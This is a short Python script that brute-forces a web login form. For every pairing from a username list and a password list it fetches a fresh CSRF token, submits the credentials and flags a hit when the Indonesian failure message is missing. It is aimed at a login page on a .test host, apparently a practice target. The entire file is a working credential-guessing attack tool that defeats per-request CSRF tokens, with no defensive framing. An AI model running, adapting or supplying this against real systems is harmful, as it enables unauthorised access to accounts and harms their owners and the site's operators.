import requests, re

def get_token(session, url):
    r = session.get(url)
    match = re.search(r'name="csrf_token"\s+value="([^"]+)"', r.text)
    return match.group(1) if match else None

def brute_force(url, userlist_path, wordlist_path, error):
    with open(userlist_path, encoding="utf-8", errors="ignore") as uf:
        users = [u.strip() for u in uf]
    with open(wordlist_path, encoding="utf-8", errors="ignore") as f:
        passwords = [p.strip() for p in f]

    user_w = max([len("Username")] + [len(u) for u in users])
    pass_w = max([len("Password")] + [len(p) for p in passwords])
    status_w = len("[+] FOUND")

    sep = f"+-{'-' * status_w}-+-{'-' * user_w}-+-{'-' * pass_w}-+"
    print(sep)
    print(f"| {'Status':<{status_w}} | {'Username':<{user_w}} | {'Password':<{pass_w}} |")
    print(sep)

    for user in users:
        for password in passwords:
            s = requests.Session()
            token = get_token(s, url)
            if not token:
                print("No token found, aborting.")
                return
            r = s.post(url, data={
                "csrf_token": token,
                "username": user,
                "password": password
            })
            status = "[+] FOUND" if error not in r.text else "[-] tried"
            print(f"| {status:<{status_w}} | {user:<{user_w}} | {password:<{pass_w}} |")

    print(sep)

brute_force("http://satu.ummi.test/pages/login.php", "userlist.txt", "passwordlist.txt", "Username atau password salah")
